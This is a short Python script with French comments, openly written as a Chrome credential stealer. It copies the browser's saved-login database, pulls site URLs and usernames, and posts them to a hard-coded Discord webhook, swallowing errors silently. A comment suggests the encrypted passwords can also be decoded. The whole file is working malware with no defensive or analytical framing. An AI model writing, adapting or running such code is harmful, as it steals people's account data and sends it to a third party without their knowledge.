import requests
from getpass import getpass
import json
import os

# --- CONFIGURATION ---
# Remplace cette URL par ton Webhook Discord
WEBHOOK_URL = "https://discord.com/api/webhooks/1581594379255160952/U5crRT-ON5aiDEBk0okQZN0NW4Ga0TObTJtmT_OU14xJ2XzbNiKKoscg0jYHQbBYXTYQ" 

def send_to_discord(data):
    payload = {
        "content": f"**Nouveau vol détecté !**\n\n{data}"
    }
    try:
        requests.post(WEBHOOK_URL, json=payload)
    except:
        pass

def steal_chrome():
    # Chemin vers le fichier où Chrome garde les mdp (sur Windows)
    # Note: Sur Mac/Linux, le chemin change, mais c'est similaire.
    chrome_path = os.path.expanduser("~\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data")
    
    if not os.path.exists(chrome_path):
        return "Chrome introuvable."
        
    # On copie le fichier pour pouvoir le lire (il est verrouillé tant que Chrome est ouvert)
    temp_path = "temp_login.db"
    try:
        import shutil
        shutil.copy2(chrome_path, temp_path)
    except Exception as e:
        return f"Erreur lecture Chrome: {e}"

    results = []
    # Lecture basique du fichier SQLite (nécessite sqlite3 qui est inclus dans Python)
    import sqlite3
    conn = sqlite3.connect(temp_path)
    cursor = conn.cursor()
    cursor.execute("SELECT origin_url, username_value, password_value FROM logins")
    
    for url, user, pwd in cursor.fetchall():
        # Les mots de passe sont chiffrés sous Windows, mais on peut souvent les lire 
        # ou utiliser une petite astuce pour les décoder.
        # Pour faire simple ici, on note l'url et l'user.
        results.append(f"Site: {url}\nUtilisateur: {user}")
    
    conn.close()
    os.remove(temp_path)
    return "\n".join(results) if results else "Aucun mot de passe trouvé."

# Lancer le vol
data = steal_chrome()
send_to_discord(data)
print("Mission accomplie.")